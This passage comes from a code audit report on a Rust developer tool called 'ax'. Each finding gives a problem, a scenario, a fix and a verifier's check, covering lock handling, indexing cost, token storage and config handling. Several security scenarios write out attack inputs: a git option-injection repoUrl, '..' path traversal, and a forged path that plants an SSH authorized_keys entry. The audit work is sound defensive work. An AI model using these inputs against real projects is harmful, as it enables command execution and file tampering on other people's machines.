- **Verifier:** REBUILDABLE contains "integrity" (integrity.rs:459-466). run_quick_check calls repair_rebuildable_indexes when any rebuildable finding exists and none is not_a_database (431-451); ax-core/src/lib.rs:76-78 calls it from the daemon start path. repair_rebuildable_indexes opens a writable pool and runs apply (504-506) with no backup, which its doc comment admits at line 478. apply runs REINDEX for "integrity" (1163-1168), FTS 'rebuild' inserts, and DELETEs for orphan cues and vector orphans. In collect, any pragma error that is neither 'not a database' nor locked/busy falls into the catch-all arm at line 734 and is classified as "integrity". is_unreadable matches only 'not a database' (785-789), so 'database disk image is malformed' and I/O errors are also sent to this unattended rewrite. The manual repair path, by contrast, takes a VACUUM INTO backup (line 1275).

#### I299. Error between ATTACH and DETACH leaves the replica database attached on a pooled connection

`crates/ax-db/src/replication.rs:639` · important · reliability · effort S · **CONFIRMED**

- **Problem:** `project` acquires a connection from the shared ax.db pool, runs `ATTACH DATABASE ? AS replicated`, then performs many fallible steps with `?` (deletes, inserts, candidate rewrites, the spawn_blocking log rename, the ledger upsert, commit) before `DETACH`. On any error the function returns, the transaction rolls back, and the connection goes back to the pool still holding the attachment (and a file handle on the assembled .db).
- **Scenario:** A log rename fails (permission, Windows file in use) or an INSERT hits a constraint. The next `project` call that draws this connection fails immediately at ATTACH with 'database replicated is already in use'. With max_connections=3 a few failures make replication fail permanently until the process restarts. The same connection also serves normal graph queries with a foreign schema attached.
- **Fix:** Wrap the attached section in a helper that always runs `DETACH DATABASE replicated` (after rollback) on the error path, or use a dedicated short-lived connection for projection and close it afterwards. Move the log rename out of the open write transaction.
- **Verifier:** replication.rs:637-723: after `ATTACH DATABASE ? AS replicated` on a PoolConnection taken from the shared pool (max_connections(3), lib.rs:167), many steps use `?` before `DETACH`: the DELETEs and INSERTs, the candidates rewrite, the spawn_blocking log rename (`.await??`), the ledger upsert and the commit. On an early return the PoolConnection is dropped and goes back to the pool still attached. ax-db has no after_release or before_acquire hook to clean it up, so the next ATTACH with the same alias on that connection fails.

#### I300. Recursive AST walks can overflow the parse-thread stack

`crates/ax-extraction/src/languages/refs.rs:48` · important · reliability · effort M · **PLAUSIBLE**

- **Problem:** walk_for_calls, walk_call_nodes, walk_for_imports, walk_fn_ref_nodes and common::walk_nodes all recurse once per tree level. They run on rayon workers with the default stack size. walk_nodes walks the whole tree once per symbol kind, and the ref walkers add up to four more full passes. Deeply nested input is not caught by is_generated, whose test is line length.
- **Scenario:** A generated but well-formatted JS or JSON-like file nests about 50k array or call levels. A stack overflow aborts the whole ax process (not a recoverable panic) during index or sync.
- **Fix:** Use an explicit stack, or a tree_sitter TreeCursor walk like collect_calls_in_range, and do one pass that dispatches on node.kind() for all symbol and call kinds.
- **Verifier:** walk_for_calls (refs.rs:48-56), walk_call_nodes, walk_for_imports, walk_fn_ref_nodes and common.rs walk_nodes do recurse once per tree level. They run in parse_pool's rayon pool (parse_pool.rs:50), which is built without stack_size, so workers get the default of about 2 MB. is_generated only checks header markers and mean line length. The mechanism is real. I did not measure frame sizes or the actual nesting depth that overflows, so whether ~50k levels aborts in practice is unverified.

#### I301. index_files reads files whole before filtering and skips the scan filters

`crates/ax-extraction/src/orchestrator.rs:564` · important · reliability · effort S · **PLAUSIBLE**

- **Problem:** index_files reads each path with read_text_file before is_extractable is checked, and has no size cap. It never applies should_skip_path or the ax.json exclude matcher. Non-extractable paths are still parsed as Language::Unknown and get a files row. The function is public and is fed by the watcher and by reindex_damaged_files.
- **Scenario:** The watcher reports node_modules/x/index.js or a 300 MB .o file. The .o file is loaded into memory and gets a files row. The node_modules file is fully indexed, then removed by the next sync_changed because the scan excludes it, so it flips back and forth.
- **Fix:** At the top of the loop, apply should_skip_path(exclude) and is_extractable/is_context_manifest before reading. Check metadata().len() against the source-store cap before read.
- **Verifier:** The mechanism is real. index_files reads with read_text_file (no size cap, lossy fallback, so binaries load) before is_extractable, which is only checked for upsert_file_content. It pushes a Language::Unknown ParseTask anyway, and both the Ok and Err branches write a files row. should_skip_path and the ax.json exclude matcher are never applied. The cited scenarios are mostly blocked upstream, though. The watcher's pending_path_is_kept (ax-sync/src/watcher.rs:192-210) drops target, node_modules, dist and .git, and also paths in the root .gitignore. So the node_modules/x/index.js flip-flop and a .o under target/ do not happen through the watcher. A flip-flop can still happen for ax.json-excluded paths, nested .gitignore rules, or binaries outside those directories, and through reindex_damaged_files.

#### I302. Enrichment spawns probe processes per file inside async code

`crates/ax-lsp/src/lib.rs:55` · important · reliability · effort M · **CONFIRMED**

- **Problem:** server_available_in calls working_binary, which runs `rustup which` and spawns every candidate with `--version` and possibly `version` via blocking Command::output. enrich_project calls it once per file on the tokio thread, and enrich_files_blocking calls it again per file. No probe has a timeout. Inside spawn_blocking, definition_ready can wait up to 15 s plus 6 x 45 s per ref, with no overall deadline.
- **Scenario:** Enriching 2,000 Rust files runs about 8,000 process spawns on an async worker and stalls other MCP requests on that runtime thread. A probe that hangs, such as a shim that waits for input, blocks the call forever.
- **Fix:** Resolve each ServerSpec once per enrich run, cached by spec id, inside spawn_blocking. Add a timeout to probes (wait_timeout or kill after N seconds) and an overall deadline or cancellation for the enrich batch.
- **Verifier:** enrich_project is async and calls server_available_in for each file on the runtime thread (lib.rs:55). That calls working_binary -> resolve_command -> rustup_which plus server_binary_works, which spawn blocking processes via Command::output with no timeout (servers.rs:99-227). enrich_files_blocking repeats the probe for each file (enrich.rs:53). definition_ready has 15 s, 45 s and 5 s waits per ref with no overall deadline. One detail is overstated: Command::output gives the child a null stdin, so a shim that waits for input does not hang. Hangs are still possible for other reasons, and the per-file spawn cost on an async worker is real.

#### I303. Hooks are installed only in .git/hooks: worktrees and core.hooksPath are skipped

`crates/ax-sync/src/git_hooks.rs:263` · important · reliability · effort M · **CONFIRMED**

- **Problem:** `project_root.join(".git").join("hooks")` assumes `.git` is a directory and that Git reads hooks from there. In a linked worktree or submodule, `.git` is a file (`gitdir: ...`), so `hooks_dir.exists()` is false and the function returns `Ok(())` without doing anything. With `core.hooksPath` set (husky, lefthook), Git ignores `.git/hooks` entirely.
- **Scenario:** A user runs `ax install` in a `git worktree` checkout or a husky-managed repo. The command reports success, but `ax sync` never runs after a commit or checkout, so the index goes stale and no warning is shown.
- **Fix:** Resolve the hooks directory with `git rev-parse --git-path hooks` (this respects core.hooksPath and worktrees), or parse the `gitdir:` file and the config. Warn when hooks are managed by another tool instead of returning Ok silently.
- **Verifier:** install_git_sync_hooks (263-266), repair_git_hooks and remove_git_sync_hooks all hard-code project_root/.git/hooks and return Ok(()) when it does not exist. This happens in a linked worktree or submodule, where .git is a file. Grep finds no core.hooksPath or git rev-parse --git-path handling. Callers (init.rs:427, sync.rs:69) treat Ok as success, so ax install reports success silently.

#### I304. Watcher errors and rescan events are dropped, and the degraded state is never set

`crates/ax-sync/src/watcher.rs:66` · important · reliability · effort M · **CONFIRMED**

- **Problem:** The notify callback ignores `Err(_)` results and events flagged `need_rescan` (FSEvents MustScanSubDirs, inotify queue overflow). `degraded` and `degraded_reason` are never written, so `is_degraded()` always returns false. `start` ignores `_opts.debounce_ms`, and `wait_until_ready` sleeps up to 100 ms and always returns true. The API suggests guarantees the code does not provide.
- **Scenario:** On Linux with a low `fs.inotify.max_user_watches`, or after a burst that overflows the queue, events are lost. The watcher keeps reporting active and not degraded, so files changed during the overflow are never synced and the index stays stale with no warning.
- **Fix:** On `Err` or a rescan flag, set degraded with the reason and queue a full `sync` (or mark all files dirty). Use `opts.debounce_ms` or remove the parameter. Implement `wait_until_ready` properly or delete it.
- **Verifier:** watcher.rs:65-69: the notify callback forwards only Ok(event) and drops Err silently. A rescan event usually carries no paths, so the loop at line 85 records nothing. The `degraded` and `degraded_reason` fields are set only in new() (lines 55-56) and never written again, so is_degraded() always returns false. start() ignores `_opts` (line 61). wait_until_ready (179-182) sleeps at most 100 ms and always returns true. Lost events after an inotify overflow or an FSEvents MustScanSubDirs are never surfaced.

#### I305. Blocking lock wait (up to 180 s of thread::sleep) is called from async code

`crates/ax-utils/src/file_lock.rs:67` · important · reliability · effort S · **CONFIRMED**

- **Problem:** `acquire_wait` loops with `std::thread::sleep` for up to `DEFAULT_LOCK_WAIT` (180 s). It is called synchronously from async fns in ax-core (`index_all` line 232, `sync` line 279, `index_files_locked` line 364) running on the tokio runtime of the MCP server and daemon. Any error from `try_lock_exclusive`, including one that is not WouldBlock (for example ENOLCK on NFS), is also treated as contention and retried for the full timeout.
- **Scenario:** While a CLI `ax index` holds the lock, an MCP-triggered sync blocks a tokio worker thread for up to 3 minutes. With a small worker pool, other MCP tool calls and the watcher task stall. On a filesystem without flock support, every sync hangs for 180 s and then reports "lock unavailable".
- **Fix:** Provide `async fn acquire_wait_async` that uses `tokio::time::sleep`, or run the wait in `spawn_blocking`. Return errors other than WouldBlock immediately (check `e.kind() == WouldBlock` or use fs2's `lock_contended_error`).
- **Verifier:** file_lock.rs:53-73: acquire_wait loops with std::thread::sleep until DEFAULT_LOCK_WAIT (180 s). ax-core/src/lib.rs calls it synchronously from async fns: index_all line 232 (acquire), sync line 279 (acquire) and index_files_locked line 364 (acquire_wait), with no spawn_blocking, so a tokio worker thread is blocked while the lock is contended. Line 114 maps every try_lock_exclusive error (`Err(_)`), not only WouldBlock, to LockUnavailable, and lines 62-68 retry that until the deadline. A filesystem without flock support therefore waits the full timeout before failing.

#### I306. Every incremental batch, and the read-path resync, runs whole-project finalize work

`crates/ax-core/src/lib.rs:1098` · important · performance · effort M · **CONFIRMED**

- **Problem:** finalize_after_extract is shared by index_all, sync, the watcher's index_files and try_resync_source. Regardless of scope it runs `index_markdown` (rescans and re-reads every doc file, deletes and reinserts all doc nodes), `index_contracts`, `db.run_maintenance()` (a full `ANALYZE` plus WAL checkpoint, ax-db lib.rs:236), graph episodes, activity engrams, rename re-anchor, anchor flags, memory consolidation and re-embed. `explore` and `build_context` call try_resync_source, whose doc comment promises a 'strictly bounded' read; only the lock waits are bounded (750 ms), the work after acquiring them is not.
- **Scenario:** On this repo (802 MB ax.db, 530 Markdown files, 66k edges) saving one .rs file triggers a full doc rescan and ANALYZE of the whole database. An ax_explore that finds one stale snippet blocks the agent for the same full pipeline while holding index_mutex and .ax/ax.lock, so concurrent syncs fail their lock wait (which feeds the dropped-pending bug above).
- **Fix:** Split finalize into a scoped part (prune + resolve for `paths`, version capture) and a full part. Run markdown/contract indexing only when a changed path is a doc/contract file (or on full index), replace ANALYZE with `PRAGMA optimize` or run it only on full index / on a timer, and give try_resync_source a minimal variant that only re-extracts and resolves the stale files.
- **Verifier:** Every call to finalize_after_extract, scoped or not, runs the following without a scope check: index_markdown, which calls scan_doc_files over the whole project, reads every doc and runs delete_doc_nodes plus a reinsert (markdown.rs:65-92); index_contracts; db.run_maintenance(), which runs a full ANALYZE plus a WAL checkpoint (ax-db lib.rs:234-241); and the memory passes. Only the capture and version steps are scoped. try_resync_source bounds only the waits for the mutex and the file lock (lib.rs:398-421) and then runs index_files_locked to completion. Its 'strictly bounded' doc comment therefore covers only lock acquisition.

#### I307. Every projection re-assembles and re-validates every peer dataset before checking whether it changed

`crates/ax-db/src/replication.rs:605` · important · performance · effort S · **CONFIRMED**

- **Problem:** `project` calls `prepare` for all foreign items first. `prepare` assembles the full graph database from chunks (hashing every chunk and the whole file), opens it, runs `PRAGMA quick_check`, per-column type scans of 13 tables, a foreign-key check and stages all logs. Only afterwards does the loop compare `manifest_digest` with the ledger and `continue` for unchanged datasets.
- **Scenario:** Three peers each publish an 800 MB graph. Every sync cycle on every node rewrites 2.4 GB to disk and runs quick_check over it, even when nothing changed since the previous cycle.
- **Fix:** Compute the manifest digest and compare it with `ax_replica_datasets` before calling prepare; only assemble and validate items whose digest differs (keep `verify` as the explicit full check).
- **Verifier:** project() calls prepare() for every foreign item first (line 605). For each item, prepare() runs assemble(), which re-reads and hashes every chunk and persists a new temp file. It also runs PRAGMA quick_check, the per-table contract and value validation and foreign_key_check, and assembles the logs. The digest check against the ledger (`old ... == &digest` -> continue) only happens afterwards, at line 633. The replica loop in server_replica.rs:379 calls server_data::apply, and so project(), on every sync cycle. The cost therefore applies even when nothing changed.

#### I308. OpenAPI sniffing reads every YAML/JSON file whole

`crates/ax-extraction/src/contracts.rs:245` · important · performance · effort S · **CONFIRMED**

- **Problem:** To check the first 400 bytes, scan_contract_files reads every .yaml, .yml and .json file in the project fully with read_to_string, which also fails on non-UTF-8 files. For each operation, get_node_ids_by_symbol is then called once (line 143). The exclude check `rel.contains(p.trim_matches('*'))` turns a `**` pattern into an empty string, which excludes every file.
- **Scenario:** A repo with a 40 MB fixtures.json and many lockfiles reads all of them on every index run only to look at 400 bytes. An ax.json exclude of "**/generated/**" becomes "/generated/", which works by accident, while "**" disables contracts entirely.
- **Fix:** Open the file and read at most 400 bytes with Read::take. Reuse the Gitignore exclude matcher from orchestrator/markdown instead of substring matching.
- **Verifier:** contracts.rs scan_contract_files reads every .yaml/.yml/.json file that does not match by name in full with std::fs::read_to_string, then keeps only contract_head's 400 bytes. A non-UTF-8 file returns Err and is skipped quietly. index_contracts runs on every full index (ax-core lib.rs:1106). Lines 141-145 call get_node_ids_by_symbol once per op. `rel.contains(p.trim_matches('*'))` turns "**" into "", which every path contains, so that pattern excludes every file, while "**/generated/**" becomes "/generated/".

#### I309. Generated files are reread and rehashed on every sync

`crates/ax-extraction/src/orchestrator.rs:572` · important · performance · effort S · **CONFIRMED**

- **Problem:** index_all and index_files skip files where is_generated is true without writing a files row. sync_changed (line 455) treats any scanned path missing from indexed_map as changed and sends it to index_files, which reads the whole file again, runs is_generated, and skips it again. The cycle never ends. A file that turns into generated output also keeps its old nodes, because nothing clears them.
- **Scenario:** A repo has 200 minified bundles or protoc outputs outside dist/. Every sync, including watcher-triggered ones, rereads and scans them all and counts them as changed, so `affected_files` is never empty.
- **Fix:** Write a files row for skipped generated files (node_count 0 plus a generated flag, or language Unknown) and call clear_file_for_reindex when a previously indexed file becomes generated.
- **Verifier:** index_all (orchestrator.rs:277) and index_files (572) `continue` on is_generated without writing a files row. scan_files does not filter generated content. sync_changed line 455 pushes every path missing from indexed_map into `changed`, which goes to index_files and into affected_files on every sync. If a file becomes generated, index_files skips it before clear_file_for_reindex, and the deleted set only covers unscanned paths, so its old nodes stay.

#### I310. find_dead_code silently caps at 10,000 nodes and runs one query per node

`crates/ax-graph/src/queries.rs:72` · important · performance · effort S · **CONFIRMED**

- **Problem:** Each kind is fetched with limit 10_000 and the result is not paged, so larger projects are silently truncated. Each node then gets its own get_incoming_edges round trip. Rust nodes never set is_exported, so all of them are candidates.
- **Scenario:** This repo has 9,143 methods, about 9k sequential queries for one call. A project with 30k methods reports dead code for only an arbitrary third of them.
- **Fix:** Use one SQL anti-join: nodes of those kinds with no incoming non-contains edge. Page it, or return a truncation flag.
- **Verifier:** queries.rs:64-89 calls search_nodes("", limit 10_000) once per kind. With an empty query, ax-db search_nodes (queries.rs:778-800) runs `SELECT * FROM nodes WHERE kind IN (..) LIMIT ? OFFSET 0` with no ORDER BY and no paging, so the rows kept are arbitrary and silently capped. Each candidate then gets its own get_incoming_edges await. The extractor in common.rs:75/109 leaves is_exported at None, so Rust nodes are never skipped. architecture_report (lib.rs:695) reaches this path.

#### I311. Framework detection rereads the repo on every incremental resolve

`crates/ax-resolution/src/frameworks/spring.rs:37` · important · performance · effort M · **CONFIRMED**

- **Problem:** `spring::detect` reads every `.java` file until it finds a Spring annotation. `run_post_extract` (mod.rs lines 76-94) runs all detectors on every call, including incremental syncs scoped to one file: `get_all_files`, package.json parsed by four detectors, and the Spring scan. The reads are blocking `std::fs` calls inside an async fn. The per-file loop also reads each file again from disk (mod.rs line 117) even though the content store has it.
- **Scenario:** In a large Java or Android repo without Spring (20k `.java` files), every watcher-triggered `ax sync` of one edited file reads all 20k files before resolving, which turns a sync that should take milliseconds into seconds and blocks a tokio worker.
- **Fix:** Detect frameworks once per index run (or cache by mtime of pom.xml, gradle and package.json) and store the result in `FrameworkRegistry`. Parse package.json once and share it. In the Spring scan, read only `src/main/**` files whose name ends in `Application.java`, or cap the scan. Read content from the stored file content or through `spawn_blocking`.
- **Verifier:** The scenario holds. spring::detect (spring.rs:24-51) runs a blocking std::fs::read_to_string on every `.java` path in file_paths and stops only when it finds a Spring annotation. In a Java repo without Spring that means it reads every .java file. FrameworkRegistry::run_post_extract (frameworks/mod.rs:70-94) always calls queries.get_all_files() and runs every detector before it looks at the scope. The scope only filters the per-file loop at line 113. That loop also re-reads each scoped file from disk at line 117. run_post_extract is reached on incremental sync: ax-core/src/lib.rs line 288 calls finalize_after_extract with Some(&sync.affected_files), and that calls resolver.resolve_all(queries, scope, ...) (lib.rs:1081), which calls run_post_extract first (resolver.rs:44-46). Nothing caches the detection results. So every scoped sync repeats the full detection scan with synchronous file IO inside an async fn.


### Platform crates (global-db, share, installer, desktop, agent, telemetry, ship, plugins) (31)

#### I312. Cursor access and refresh tokens are written to ~/.ax/cursor-auth/*.json with default (world-readable) permissions

`crates/ax-agent/src/cursor_auth.rs:394` · important · security · effort S · **CONFIRMED**

- **Problem:** save_profile, write_auth_json (line 184) and the manifest use fs::write, which creates files with the umask default (usually 0644). The profile JSON holds `auth_json.access_token`, `refresh_token` and all cursorAuth/* values in clear text.
- **Scenario:** On a shared Linux host, or any machine where the home directory is group- or world-readable, another local user can read ~/.ax/cursor-auth/enterprise.json and take over the Cursor account with the refresh token.
- **Fix:** Create the directory with 0700 and the files with 0600 (OpenOptions plus std::os::unix::fs::OpenOptionsExt::mode), and write atomically through a temp file plus rename. Consider the OS keychain for the token fields.
- **Verifier:** cursor_auth.rs:394-398 (save_profile), 184 (write_auth_json) and 377-381 (save_manifest) all use fs::write. No OpenOptions mode or set_permissions is used, so the files get umask-default permissions (usually 0644), and create_dir_all also leaves the directory with default permissions. The snapshot serializes auth_json (access_token and refresh_token) and all cursorAuth/* vscdb keys in clear text. Real exposure depends on the home directory's permissions; on macOS the home directory is usually 0750, which limits it, but on shared Linux hosts it holds.

#### I313. git clone receives a repository-controlled remote with no `--` separator, and config paths may point outside the project

`crates/ax-docs-catalog/src/lib.rs:341` · important · security · effort S · **CONFIRMED**

- **Problem:** `wiki_remote`, `wiki_local` and `jsonl_path` come from ax.json in the project being synced (often a cloned repository). The remote goes to `git clone <remote> <local>` with no `--`, so a value starting with `-` is parsed as a git option. config.rs:51 `project_root.join(v)` accepts absolute paths and `..`, so jsonl_path and wiki_local can point anywhere, and write_jsonl overwrites that file.
- **Scenario:** A hostile repository ships ax.json with `"jsonl_path": "/Users/me/.zshrc"`. Running `ax docs-catalog sync` (or its MCP/web trigger) in that checkout replaces the user's shell rc with JSONL. A remote such as `--upload-pack=...` or `-c...` is parsed as an option instead of a URL.
- **Fix:** Insert "--" before the remote and local path arguments, reject remotes that start with '-', and require resolved wiki_local, jsonl_path, docs_root and similar paths to stay inside project_root (reject absolute paths and `..`).
- **Verifier:** config.rs builds every path with `project_root.join(v)` from ax.json/.ax.json docsCatalog. Path::join with an absolute value replaces the root, and '..' is not rejected. lib.rs:217-221 writes the JSONL to cfg.jsonl_path with std::fs::write, even on a dry run, because the write happens before the dry_run check. lib.rs:341-343 runs `git clone <remote> <local>` with no `--`. A remote such as `--upload-pack=<cmd>` is parsed as an option, and local then serves as the repository argument, which gives local command execution. The ax-web POST /sync (docs_catalog.rs) and the CLI both reach this path.

#### I314. The strongest-role projection ranks Approver above Admin, so a member with Admin plus Approver loses all admin scopes

`crates/ax-global-db/src/access.rs:284` · important · security · effort M · **CONFIRMED**

- **Problem:** update_member_roles sorts roles Owner < Approver < Admin < Member < Readonly and stores the first as team_members.role. Authorization (authenticate_client_token, create_client, update_client_scopes, list_clients, and web_auth.rs:1398 `role.permits("admin:team")`) uses only that single column. Approver's default scopes do not include admin:clients, admin:team or admin:nodes.
- **Scenario:** An owner gives a teammate roles [Admin, Approver]. team_members.role becomes 'approver', the admin pages return 403, and creating a client with admin:clients fails with "scope exceeds the member role", even though member_roles holds Admin.
- **Fix:** Compute effective scopes as the union over every member_roles row (a helper that loads the role set and checks any(role.permits(scope))) and use it at every authorization site. At least order the projection by scope breadth (Owner > Admin > Approver).
- **Verifier:** access.rs:276-284 sorts Owner=0, Approver=1, Admin=2, so a role set of [Admin, Approver] stores 'approver' in team_members.role. Approver's default_scopes (lines 86-93) lack admin:clients, admin:team and admin:nodes, and permits() (line 122) checks only that single role. Every authorization site reads only tm.role: access.rs:382, 567/592, 616, 675/710, and web_auth.rs:1398 `role.permits("admin:team")`. member_roles is only used for display (line 504). An Admin+Approver member therefore loses admin access. The existing test (line 1264) only covers Admin together with weaker roles, so it does not catch this.

#### I315. Issuing a new node credential leaves every earlier node token valid

`crates/ax-global-db/src/access.rs:905` · important · security · effort S · **CONFIRMED**

- **Problem:** issue_node_credential inserts a new node_credentials row and points replication_nodes.credential_id at it, but does not revoke older credentials. authenticate_node_token never compares nc.id with rn.credential_id. rotate_client_credential does revoke earlier credentials for clients, but nodes have no equivalent.
- **Scenario:** An admin suspects a replica token leaked and re-issues the node credential. The leaked axn_ token still authenticates and keeps pulling project data until the whole node is revoked.
- **Fix:** In the same transaction, run `UPDATE node_credentials SET revoked_at=CURRENT_TIMESTAMP WHERE node_id=? AND id != ? AND revoked_at IS NULL`, or require `nc.id = rn.credential_id` in authenticate_node_token.
- **Verifier:** issue_node_credential (access.rs:905-931) inserts a new node_credentials row and sets replication_nodes.credential_id, but never revokes the earlier credentials. authenticate_node_token (lines 989-1007) accepts any credential with revoked_at IS NULL and trust_state='trusted', and never compares nc.id with rn.credential_id. The only place node_credentials.revoked_at is ever set is revoke_node (lines 1066-1073), which revokes the whole node. An earlier axn_ token therefore stays valid after re-issue.

#### I316. Git/GitLab API token is stored in the project ax.json and returned in clear by the share config API

`crates/ax-share/src/config.rs:123` · important · security · effort M · **CONFIRMED**

- **Problem:** GithubShareConfig.token is a plain serialized field. write_project_share_config writes it into `<project>/ax.json`, a file that is normally committed. share_config_for_api (sync.rs:147) returns the full ShareConfig, and ax-web policy_share.rs:68 sends it as JSON to any Command Center client, including remote share sessions.
- **Scenario:** A team lead configures a GitLab PAT in Policy Sync settings. ax.json is committed with `"token":"glpat-..."` and pushed. Anyone with read access to the repo or the shared Command Center gets a token with write access to the policy repo.
- **Fix:** Keep the token out of ax.json: store it under ~/.ax/auth (0600, like microsoft.json) or in the OS keychain, keyed by repo URL. Mark the field `#[serde(skip_serializing)]` for the API response (or return only `hasToken: bool`), and accept it only on PUT.
- **Verifier:** GithubShareConfig.token (config.rs:123) is a plain Serialize field. write_project_share_config writes the whole ShareConfig into <project>/ax.json. share_config_for_api (sync.rs:147) returns load_share_config unredacted, and ax-web get_share_config/put_share_config (policy_share.rs:68/90) serialize it straight into the JSON response through config_response, with no masking. ax init adds no gitignore entry for ax.json, and the file holds team-shared project settings, so committing it is realistic. This repo happens to gitignore ax.json itself.

#### I317. repo_url/subpath from ax.json allow git option injection and deletion outside the clone dir

`crates/ax-share/src/providers/github.rs:34` · important · security · effort S · **PLAUSIBLE**

- **Problem:** The URL is passed as a positional argument with no `--` before it, so a value starting with `-` is parsed as a git option. subpath is joined onto clone_dir unchecked, so `..` components escape the clone. push_github then runs `remove_dir_all(base/policy/shared)` (line 157) and copies files there. pull_github reads from that outside path.
- **Scenario:** A cloned repo ships ax.json with `share.github.repoUrl = "--upload-pack=touch /tmp/pwned"`: sync runs the command. With `subpath = "../../../../../home/me/work/app/.ax"`, a push deletes /home/me/work/app/.ax/policy/shared, and a pull imports arbitrary local files as policy.
- **Fix:** Insert `--` before the URL and destination in `git clone`. Reject URLs that start with `-` and allow only https/ssh/scp-like/file forms. Validate subpath: no absolute paths, no `..` components. After joining, canonicalize and assert the result starts with clone_dir.
- **Verifier:** The subpath traversal is real. github.rs pull and push do `clone_dir.join(sub)`, and trim_matches('/') strips only leading and trailing slashes, so `..` components survive. push_github then runs remove_dir_all(base/policy/shared) and copies files there, outside the clone, and pull reads from the outside path. The option-injection example does not work as described. url is a single argv element, so `--upload-pack=...` is parsed as an option, clone_dir becomes the lone positional repository, and that path does not exist (it was just removed), so git fails before any transport runs. A `--` separator is still good hygiene. Impact depends on a malicious ax.json being synced.

#### I318. GitLab pull writes files to paths taken from the server response without containment checks

`crates/ax-share/src/providers/gitlab_api.rs:239` · important · security · effort S · **CONFIRMED**

- **Problem:** `dest = pull_dir.join(rel)`, where rel is the server-reported tree path with only a prefix stripped. A path such as `policy/shared/../../../../.bashrc`, or an absolute path, escapes pull_dir. http:// repo URLs are accepted (parse_target), so a man-in-the-middle can forge the tree listing as well as a compromised server.
- **Scenario:** repoUrl is `http://gitlab.internal/...`. An attacker on the network answers the tree call with `{"type":"blob","path":".ax/policy/shared/../../../../../.ssh/authorized_keys"}` and the raw call with their key. The pull writes it into the user's home directory.
- **Fix:** Reject any rel that has `..`, a leading `/`, or a drive prefix (check Path::components for only Normal parts) before joining. Require https unless the user opts into http explicitly, and never send PRIVATE-TOKEN over http.
- **Verifier:** In pull_gitlab_api (lines 229-243), rel is the server-supplied tree path with only a prefix removed. The only filter is rel.starts_with("policy/shared/"), which a path like policy/shared/../../x passes. dest = pull_dir.join(rel) is written with fs::write, and nothing normalizes the path or checks that it stays inside pull_dir, so '..' components escape. parse_target (lines 77-81) explicitly accepts the http scheme, so a MITM is possible as well as a malicious server. The OneDrive pull, by contrast, runs sanitize_name on each name.

#### I319. An opt-out made in another process is ignored by running servers, which keep recording and sending

`crates/ax-telemetry/src/lib.rs:465` · important · security · effort S · **CONFIRMED**

- **Problem:** read_config caches the config for the life of the process (config_cache is cleared only by set_enabled in the same process). send_batch only checks that a config exists, never `config.enabled`. A long-running `ax serve --mcp` or `ax web` therefore keeps recording with the cached enabled=true. It re-creates the queue that `ax telemetry off` just deleted, and posts it, because the freshly read config still exists.
- **Scenario:** A user runs `ax telemetry off` in a terminal while their IDE's ax MCP server is running. That server keeps sending usage rollups to getax.wenneker.io until it restarts, against the user's stated choice.
- **Fix:** In send_batch, return without sending (and drop the batch) when `!config.enabled`. Invalidate config_cache by mtime or re-read it in begin_flush. Re-check DO_NOT_TRACK / AX_TELEMETRY there too.
- **Verifier:** read_config (lib.rs:360-369) caches the config in config_cache for the life of the process. Only set_enabled in the same process clears it (line 221). is_enabled/get_status, used by record_usage, record_lifecycle and begin_flush, therefore keeps seeing the cached enabled=true after another process runs `ax telemetry off`. begin_flush then calls persist_sync, which re-creates the queue the other process deleted, and passes read_config_sync() to send_batch. send_batch (lines 459-465) only checks that the config is Some, never config.enabled. So the long-running server still posts batches.

#### I320. A malformed ~/.ax/config.json is silently replaced with only agents/workspace on the next save

`crates/ax-agent/src/config.rs:64` · important · correctness · effort M · **CONFIRMED**

- **Problem:** read_config_root turns a read or parse failure into `{}`. save_global_config merges into that value and writes it back with a plain fs::write (not atomic, no lock). Every other top-level key (index, policy, offload endpoint, and so on) is dropped. Concurrent load-modify-save calls from the CLI and ax-web also lose each other's updates.
- **Scenario:** The user hand-edits config.json and leaves a trailing comma, or a crash mid-fs::write leaves it truncated. The next profile create or recent-project touch writes `{"agents":…,"workspace":…}`, and the offload endpoint and other settings are gone for good.
- **Fix:** Have read_config_root return Result and refuse to save when an existing file does not parse. Write through a temp file plus rename, and serialize writers with a file lock (or route every config write through one helper that does this).
- **Verifier:** config.rs:60-71: in read_config_root, both read_to_string(...).unwrap_or_default() and from_str(...).unwrap_or_default() turn a malformed file into `{}`. save_global_config (lines 84-103) merges only `agents` and `workspace` into that value and writes it back with a plain fs::write, with no temp-file rename and no lock. So every other top-level key is dropped on the next save. load_global_config also falls back to defaults, so the existing profiles and recent projects are lost as well. The load-modify-save in save_agents_config and save_workspace_config is unsynchronized, so concurrent updates can be lost too.

#### I321. upsert_marked_file panics when the END marker comes before the START marker

`crates/ax-installer/src/cli_only.rs:264` · important · correctness · effort S · **CONFIRMED**

- **Problem:** The code finds the first AX_CLI_START and the first AX_CLI_END on their own and calls `content.replace_range(s..end, ...)` without checking `s < e`. If END comes first, the range is inverted and replace_range panics. verify_cli_only already handles reversed markers (there is a test for it), but install does not.
- **Scenario:** AGENTS.md holds a hand-edited or merge-conflicted block where `<!-- AX_CLI_END -->` comes before `<!-- AX_CLI_START -->`, or a doc quotes the END marker earlier. `ax init --mode cli-only` crashes with `slice index starts at X but ends at Y`.
- **Fix:** Search for END only after START (`content[s..].find(AX_CLI_END)`). If the order is wrong, append a fresh block or return an error instead of slicing. Add a test next to reversed_markers_fall_back_to_the_whole_file.
- **Verifier:** cli_only.rs:262-264 takes content.find(AX_CLI_START) and content.find(AX_CLI_END) separately and calls replace_range(s..e+len) without checking the order. If the first END comes before the first START, so that e+len <= s, String::replace_range panics on the inverted range. Reaching it needs a hand-edited or quoted marker, but the panic itself is certain.

#### I322. Unparsable ~/.ax/config.json is silently replaced by scaffold defaults

`crates/ax-installer/src/lib.rs:50` · important · correctness · effort S · **CONFIRMED**

- **Problem:** ensure_global_config maps a read or parse failure, or a non-object root, to `{}`, marks it changed, and overwrites the file. The same pattern appears in ax-share microsoft.rs:74 (write_ms_client_id_to_config) and config.rs:240 (write_share_at, which rewrites the project ax.json). In each case the user's configuration is lost instead of an error being reported.
- **Scenario:** A user hand-edits ~/.ax/config.json and leaves a trailing comma. The next `ax init` rewrites it as `{index:{...}, policy:{storage:"files"}}`, and their index excludes, share client ID and other keys are gone. Saving share settings in the web UI does the same to a project ax.json that has a syntax error.
- **Fix:** Only start from `{}` when the file does not exist. When it exists but does not parse, return or log an error and leave it alone (or back it up to config.json.bak first). Write through a temp file and rename.
